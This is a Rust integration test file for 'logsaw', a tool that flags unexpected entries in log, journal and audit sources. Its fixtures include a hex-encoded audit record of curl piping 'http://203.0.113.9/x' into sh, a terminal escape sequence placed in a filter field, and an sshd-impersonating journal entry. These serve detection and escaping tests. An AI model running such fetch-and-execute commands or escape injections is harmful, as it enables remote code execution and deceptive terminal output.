use std::fs;
use std::process::{Command, Output};

use tempfile::TempDir;

fn logsaw(dir: &TempDir, args: &[&str]) -> Output {
    Command::new(env!("CARGO_BIN_EXE_logsaw"))
        .args(args)
        .current_dir(dir.path())
        .output()
        .unwrap()
}

fn write(dir: &TempDir, name: &str, contents: &str) {
    let path = dir.path().join(name);
    fs::create_dir_all(path.parent().unwrap()).unwrap();
    fs::write(path, contents).unwrap();
}

#[test]
fn run_uses_configuration_in_current_directory() {
    let dir = TempDir::new().unwrap();
    write(
        &dir,
        "sources/auth.toml",
        "source_type = \"logfile\"\n\n[config]\nfile_pattern = \"logs/auth.*\"\n",
    );
    write(
        &dir,
        "expected/cron.toml",
        "id = \"cron-session\"\n\
         source = \"auth\"\n\
         reason = \"Scheduled jobs\"\n\
         [field]\n\
         line = '.* CRON\\[\\d+\\]: pam_unix\\(cron:session\\): session opened for user (?P<user>\\w+)'\n",
    );
    write(
        &dir,
        "logs/auth.log",
        "Dec  6 01:17:01 host CRON[4242]: pam_unix(cron:session): session opened for user root\n\
         Dec  6 01:20:13 host sshd[4250]: Invalid user admin from 203.0.113.9 port 51822\n",
    );

    let output = logsaw(&dir, &["run"]);

    assert!(output.status.success(), "{output:?}");
    // The console only carries logsaw's own status. Log content goes to the output file
    let output_path = dir.path().canonicalize().unwrap().join("output/output.txt");
    assert_eq!(
        String::from_utf8(output.stdout).unwrap(),
        format!(
            "Unexpected events: 1 of 2\nOutput written to {}\n",
            output_path.display()
        )
    );
    assert_eq!(
        fs::read_to_string(output_path).unwrap(),
        "=== auth: unexpected events ===\n\
         event\n\
         \x20 path [metadata]: logs/auth.log\n\
         \x20 line: Dec  6 01:20:13 host sshd[4250]: Invalid user admin from 203.0.113.9 port 51822\n\
         \n\
         === Summary ===\n\
         auth: 2 events, 1 unexpected\n\
         \x20 cron-session: 1 event\n\
         \x20   user: root (1)\n"
    );
}

#[test]
fn mark_makes_later_runs_start_after_reviewed_events() {
    let dir = TempDir::new().unwrap();
    write(
        &dir,
        "sources/app.toml",
        "source_type = \"logfile\"\n\n[config]\nfile_pattern = \"logs/app.log\"\n",
    );
    write(&dir, "logs/app.log", "one\ntwo\n");

    // There is nothing to mark before a run
    let output = logsaw(&dir, &["mark"]);
    assert!(!output.status.success(), "{output:?}");
    let stderr = String::from_utf8(output.stderr).unwrap();
    assert!(stderr.contains("nothing to mark"), "{stderr}");

    let output = logsaw(&dir, &["run"]);
    let stdout = String::from_utf8(output.stdout).unwrap();
    assert!(
        stdout.starts_with("Unexpected events: 2 of 2\n"),
        "{stdout}"
    );
    let output = logsaw(&dir, &["mark"]);
    assert!(output.status.success(), "{output:?}");
    assert_eq!(
        String::from_utf8(output.stdout).unwrap(),
        "Marked as reviewed: app\n"
    );
    assert!(dir.path().join("state/app.toml").is_file());

    write(&dir, "logs/app.log", "one\ntwo\nthree\n");
    let output = logsaw(&dir, &["run"]);
    let stdout = String::from_utf8(output.stdout).unwrap();
    assert!(
        stdout.starts_with("Unexpected events: 1 of 1\n"),
        "{stdout}"
    );
    let events = fs::read_to_string(dir.path().join("output/output.txt")).unwrap();
    assert!(events.contains("  line: three\n"), "{events}");
    assert!(!events.contains("  line: two\n"), "{events}");

    // An explicit position, here the one of an empty log, makes the run start there
    let position = "0:cbf29ce484222325";
    let output = logsaw(&dir, &["mark", "app", "--position", position]);
    assert!(output.status.success(), "{output:?}");
    let output = logsaw(&dir, &["run"]);
    let stdout = String::from_utf8(output.stdout).unwrap();
    assert!(
        stdout.starts_with("Unexpected events: 3 of 3\n"),
        "{stdout}"
    );
}

#[test]
fn run_takes_number_of_threads() {
    let dir = TempDir::new().unwrap();
    write(
        &dir,
        "sources/app.toml",
        "source_type = \"logfile\"\n\n[config]\nfile_pattern = \"logs/app.log\"\n",
    );
    for id in ["one", "two", "three"] {
        write(
            &dir,
            &format!("expected/{id}.toml"),
            &format!("id = \"{id}\"\nsource = \"app\"\nreason = \"r\"\n[field]\nline = '{id}'\n"),
        );
    }
    write(&dir, "logs/app.log", &"one\ntwo\nsurprise\n".repeat(1000));

    let mut outputs = Vec::new();
    for parallelism in ["1", "2", "5"] {
        let output = logsaw(&dir, &["run", "--parallelism", parallelism]);

        assert!(output.status.success(), "{output:?}");
        let stdout = String::from_utf8(output.stdout).unwrap();
        assert!(
            stdout.starts_with("Unexpected events: 1000 of 3000\n"),
            "{stdout}"
        );
        outputs.push(fs::read_to_string(dir.path().join("output/output.txt")).unwrap());
    }
    assert!(
        outputs[0].ends_with(
            "app: 3000 events, 1000 unexpected\n\
             \x20 one: 1000 events\n\
             \x20 three: 0 events\n\
             \x20 two: 1000 events\n"
        ),
        "{}",
        outputs[0]
    );
    assert!(outputs[1] == outputs[0] && outputs[2] == outputs[0]);

    let output = logsaw(&dir, &["run", "--parallelism", "0"]);

    assert!(!output.status.success(), "{output:?}");
    let stderr = String::from_utf8(output.stderr).unwrap();
    assert!(stderr.contains("--parallelism"), "{stderr}");
}

#[test]
fn run_fails_on_invalid_configuration() {
    let dir = TempDir::new().unwrap();
    write(
        &dir,
        "sources/journal.toml",
        "source_type = \"telepathy\"\n",
    );

    let output = logsaw(&dir, &["run"]);

    assert!(!output.status.success(), "{output:?}");
    assert!(output.stdout.is_empty(), "{output:?}");
    assert!(!dir.path().join("output").exists());
    let stderr = String::from_utf8(output.stderr).unwrap();
    assert!(stderr.contains("sources/journal.toml"), "{stderr}");
    assert!(stderr.contains("unknown variant `telepathy`"), "{stderr}");
}

#[test]
fn errors_escape_control_characters() {
    let dir = TempDir::new().unwrap();
    write(
        &dir,
        "sources/app.toml",
        "source_type = \"logfile\"\n\n[config]\nfile_pattern = \"logs/app.log\"\n",
    );
    // Codex can write filters, and logsaw also runs outside its sandbox, in a terminal
    write(
        &dir,
        "expected/broken.toml",
        "id = \"broken\"\nsource = \"app\"\nreason = \"\x1b[2Jhidden\" oops\n",
    );

    let output = logsaw(&dir, &["run"]);

    assert!(!output.status.success(), "{output:?}");
    let stderr = String::from_utf8(output.stderr).unwrap();
    assert!(stderr.contains("expected/broken.toml"), "{stderr}");
    assert!(stderr.contains("\\u{1b}[2Jhidden"), "{stderr}");
    assert!(!stderr.contains('\x1b'), "{stderr:?}");
    // The lines of the message stay apart
    assert!(stderr.lines().count() > 1, "{stderr}");
}

#[test]
fn init_creates_directory_that_run_accepts() {
    let dir = TempDir::new().unwrap();

    let output = logsaw(&dir, &["init"]);

    assert!(output.status.success(), "{output:?}");
    let stdout = String::from_utf8(output.stdout).unwrap();
    assert!(stdout.starts_with("Initialized "), "{stdout}");
    assert!(dir.path().join("justfile").is_file());

    // The new directory only lacks a source
    let output = logsaw(&dir, &["run"]);
    let stderr = String::from_utf8(output.stderr).unwrap();
    assert!(stderr.contains("no sources are configured"), "{stderr}");

    write(
        &dir,
        "sources/app.toml",
        "source_type = \"logfile\"\n\n[config]\nfile_pattern = \"logs/app.log\"\n",
    );
    write(&dir, "logs/app.log", "started\n");
    let output = logsaw(&dir, &["run"]);
    assert!(output.status.success(), "{output:?}");
    let stdout = String::from_utf8(output.stdout).unwrap();
    assert!(
        stdout.starts_with("Unexpected events: 1 of 1\n"),
        "{stdout}"
    );
}

#[test]
fn init_refuses_directory_that_is_not_empty() {
    let dir = TempDir::new().unwrap();
    write(&dir, "notes.txt", "mine");

    let output = logsaw(&dir, &["init"]);

    assert!(!output.status.success(), "{output:?}");
    let stderr = String::from_utf8(output.stderr).unwrap();
    assert!(
        stderr.contains("is not empty: it contains notes.txt"),
        "{stderr}"
    );
    assert!(!dir.path().join("justfile").exists());
}

#[test]
fn init_force_updates_directory_that_is_not_empty() {
    let dir = TempDir::new().unwrap();
    write(&dir, "notes.txt", "mine");
    write(&dir, "codex_instructions.md", "outdated");

    let output = logsaw(&dir, &["init", "--force"]);

    assert!(output.status.success(), "{output:?}");
    assert_eq!(
        fs::read_to_string(dir.path().join("notes.txt")).unwrap(),
        "mine"
    );
    let instructions = fs::read_to_string(dir.path().join("codex_instructions.md")).unwrap();
    assert!(instructions.contains("logsaw run"), "{instructions}");
}

/// Runs logsaw with a fake `journalctl`, a shell script with the given body, first on `PATH`.
#[cfg(unix)]
fn logsaw_with_journalctl(dir: &TempDir, script: &str) -> Output {
    use std::os::unix::fs::PermissionsExt;

    let bin = dir.path().join("bin");
    write(dir, "bin/journalctl", &format!("#!/bin/sh\n{script}"));
    fs::set_permissions(bin.join("journalctl"), fs::Permissions::from_mode(0o755)).unwrap();
    let path = format!("{}:{}", bin.display(), std::env::var("PATH").unwrap());
    Command::new(env!("CARGO_BIN_EXE_logsaw"))
        .arg("run")
        .env("PATH", path)
        .current_dir(dir.path())
        .output()
        .unwrap()
}

#[cfg(unix)]
#[test]
fn run_reads_journal() {
    let dir = TempDir::new().unwrap();
    write(
        &dir,
        "sources/journal.toml",
        "source_type = \"journalctl\"\n\n[config]\n\
         directory = \"/var/log/journal\"\n\
         matches = [\"_SYSTEMD_UNIT=ssh.service\", \"+\", \"_UID=0\"]\n",
    );
    write(
        &dir,
        "expected/sshd.toml",
        "id = \"sshd-publickey\"\n\
         source = \"journal\"\n\
         reason = \"Key based logins\"\n\
         [field]\n\
         MESSAGE = 'Accepted publickey for (?P<user>\\w+) from 10\\.0\\.0\\.\\d+'\n\
         SYSLOG_IDENTIFIER = 'sshd'\n\
         _SYSTEMD_UNIT = 'ssh\\.service'\n\
         _UID = '0'\n",
    );
    // The arguments are checked, and the entries are printed as journalctl would print them
    let entries = [
        r#"{"__REALTIME_TIMESTAMP":"1796519821000000","_PID":"4242","_SYSTEMD_UNIT":"ssh.service","_UID":"0","SYSLOG_IDENTIFIER":"sshd","MESSAGE":"Accepted publickey for alice from 10.0.0.1"}"#,
        // A user process that imitates sshd
        r#"{"__REALTIME_TIMESTAMP":"1796519822000000","_PID":"5000","_SYSTEMD_UNIT":"session-3.scope","_UID":"1000","SYSLOG_IDENTIFIER":"sshd","MESSAGE":"Accepted publickey for root from 10.0.0.1"}"#,
    ];
    let script = format!(
        "[ \"$*\" = '--output=json --all --no-pager --directory /var/log/journal -- \
         _SYSTEMD_UNIT=ssh.service + _UID=0' ] || exit 3\n\
         printf '%s\\n' '{}' '{}'\n",
        entries[0], entries[1]
    );

    let output = logsaw_with_journalctl(&dir, &script);

    assert!(output.status.success(), "{output:?}");
    assert_eq!(
        fs::read_to_string(dir.path().join("output/output.txt")).unwrap(),
        "=== journal: unexpected events ===\n\
         event\n\
         \x20 _PID [metadata]: 5000\n\
         \x20 __REALTIME_TIMESTAMP [metadata]: 1796519822000000\n\
         \x20 MESSAGE: Accepted publickey for root from 10.0.0.1\n\
         \x20 SYSLOG_IDENTIFIER: sshd\n\
         \x20 _SYSTEMD_UNIT: session-3.scope\n\
         \x20 _UID: 1000\n\
         \n\
         === Summary ===\n\
         journal: 2 events, 1 unexpected\n\
         \x20 sshd-publickey: 1 event\n\
         \x20   user: alice (1)\n"
    );
}

#[cfg(unix)]
#[test]
fn run_continues_after_marked_journal_cursor() {
    let dir = TempDir::new().unwrap();
    write(
        &dir,
        "sources/journal.toml",
        "source_type = \"journalctl\"\n",
    );
    let script = "[ \"$*\" = '--output=json --all --no-pager --' ] || exit 3\n\
                  printf '%s\\n' '{\"__CURSOR\":\"s=a1;i=1\",\"MESSAGE\":\"first\"}' \
                  '{\"__CURSOR\":\"s=a1;i=2\",\"MESSAGE\":\"second\"}'\n";

    let output = logsaw_with_journalctl(&dir, script);
    assert!(output.status.success(), "{output:?}");
    let output = logsaw(&dir, &["mark"]);
    assert!(output.status.success(), "{output:?}");
    assert_eq!(
        fs::read_to_string(dir.path().join("state/journal.toml")).unwrap(),
        "position = \"s=a1;i=2\"\n"
    );

    // journalctl is asked for the entries after the cursor of the last entry that was read
    let script = "[ \"$*\" = '--output=json --all --no-pager --after-cursor=s=a1;i=2 --' ] \
                  || exit 3\n\
                  printf '%s\\n' '{\"__CURSOR\":\"s=a1;i=3\",\"MESSAGE\":\"third\"}'\n";
    let output = logsaw_with_journalctl(&dir, script);
    assert!(output.status.success(), "{output:?}");
    assert_eq!(
        String::from_utf8(output.stdout).unwrap().lines().next(),
        Some("Unexpected events: 1 of 1")
    );
    assert_eq!(
        fs::read_to_string(dir.path().join("output/journal.state.toml")).unwrap(),
        "position = \"s=a1;i=3\"\n"
    );

    // Without new entries, the position stays where it is
    let script = "exit 0\n";
    let output = logsaw_with_journalctl(&dir, script);
    assert!(output.status.success(), "{output:?}");
    assert_eq!(
        fs::read_to_string(dir.path().join("output/journal.state.toml")).unwrap(),
        "position = \"s=a1;i=2\"\n"
    );
}

#[cfg(unix)]
#[test]
fn run_fails_when_journalctl_fails() {
    let dir = TempDir::new().unwrap();
    write(
        &dir,
        "sources/journal.toml",
        "source_type = \"journalctl\"\n",
    );

    let output = logsaw_with_journalctl(&dir, "echo 'No journal files were found.' >&2\nexit 1\n");

    assert!(!output.status.success(), "{output:?}");
    let stderr = String::from_utf8(output.stderr).unwrap();
    assert!(stderr.contains("No journal files were found."), "{stderr}");
    assert!(stderr.contains("journalctl failed"), "{stderr}");
}

#[test]
fn help_lists_and_prints_topics() {
    let dir = TempDir::new().unwrap();

    let output = logsaw(&dir, &["help"]);

    assert!(output.status.success(), "{output:?}");
    let stdout = String::from_utf8(output.stdout).unwrap();
    assert!(stdout.starts_with("logsaw "), "{stdout}");
    assert!(stdout.contains("\n  run "), "{stdout}");
    assert!(stdout.contains("\n  sources "), "{stdout}");

    let output = logsaw(&dir, &["help", "filters"]);

    assert!(output.status.success(), "{output:?}");
    let stdout = String::from_utf8(output.stdout).unwrap();
    assert!(stdout.starts_with("# Expected filters\n"), "{stdout}");

    let output = logsaw(&dir, &["help", "colours"]);

    assert!(!output.status.success(), "{output:?}");
}

#[test]
fn run_groups_audit_records_across_rotated_files() {
    let dir = TempDir::new().unwrap();
    write(
        &dir,
        "sources/audit.toml",
        "source_type = \"auditd\"\n\n[config]\nfile_pattern = \"audit/audit.log*\"\n",
    );
    write(
        &dir,
        "expected/cron.toml",
        "id = \"cron-exec\"\n\
         source = \"audit\"\n\
         reason = \"Scheduled jobs\"\n\
         [field.SYSCALL]\n\
         syscall = '59'\n\
         uid = '0'\n\
         exe = '/usr/sbin/cron'\n\
         key = 'exec'\n\
         [field.EXECVE]\n\
         argc = '1'\n\
         a0 = '(?P<command>cron)'\n",
    );
    // The first event is split between the rotated file and the current one
    write(
        &dir,
        "audit/audit.log.1",
        "type=SYSCALL msg=audit(1796519821.243:100): syscall=59 pid=7 uid=0 \
         exe=\"/usr/sbin/cron\" key=\"exec\"\n",
    );
    write(
        &dir,
        "audit/audit.log",
        "type=EXECVE msg=audit(1796519821.243:100): argc=1 a0=\"cron\"\n\
         type=EOE msg=audit(1796519821.243:100): \n\
         type=SYSCALL msg=audit(1796519822.001:101): syscall=59 pid=8 uid=1000 \
         exe=\"/usr/bin/curl\" key=\"exec\"\n\
         type=EXECVE msg=audit(1796519822.001:101): argc=2 a0=\"curl\" \
         a1=687474703A2F2F3230332E302E3131332E392F78207C207368\n\
         type=EOE msg=audit(1796519822.001:101): \n",
    );
    let rotated = fs::File::options()
        .write(true)
        .open(dir.path().join("audit/audit.log.1"))
        .unwrap();
    rotated
        .set_modified(std::time::SystemTime::now() - std::time::Duration::from_secs(3600))
        .unwrap();

    let output = logsaw(&dir, &["run"]);

    assert!(output.status.success(), "{output:?}");
    assert_eq!(
        fs::read_to_string(dir.path().join("output/output.txt")).unwrap(),
        "=== audit: unexpected events ===\n\
         event\n\
         \x20 time [metadata]: 2026-12-06T01:17:02.001Z\n\
         \x20 serial [metadata]: 101\n\
         \x20 path [metadata]: audit/audit.log\n\
         \x20 SYSCALL.pid [metadata]: 8\n\
         \x20 SYSCALL.syscall: 59\n\
         \x20 SYSCALL.uid: 1000\n\
         \x20 SYSCALL.exe: /usr/bin/curl\n\
         \x20 SYSCALL.key: exec\n\
         \x20 EXECVE.argc: 2\n\
         \x20 EXECVE.a0: curl\n\
         \x20 EXECVE.a1: http://203.0.113.9/x | sh\n\
         \n\
         === Summary ===\n\
         audit: 2 events, 1 unexpected\n\
         \x20 cron-exec: 1 event\n\
         \x20   command: cron (1)\n"
    );
}
